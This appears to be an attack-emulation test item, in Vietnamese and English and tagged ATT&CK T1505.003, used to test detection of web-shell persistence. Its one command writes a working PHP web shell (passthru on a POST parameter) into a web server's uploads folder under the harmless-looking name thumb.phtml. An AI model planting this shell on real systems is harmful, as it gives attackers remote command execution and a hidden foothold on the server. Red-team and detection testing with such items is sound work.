# id: H-T1505.003-webshell-variant
# attack: T1505.003
# tactic: persistence
# name: Webshell PHP viết kiểu khác (passthru, tên file .phtml)
# executor: victim-www
printf '%s\n' '<?php @passthru($_POST["x"]); ?>' > /var/www/html/uploads/thumb.phtml
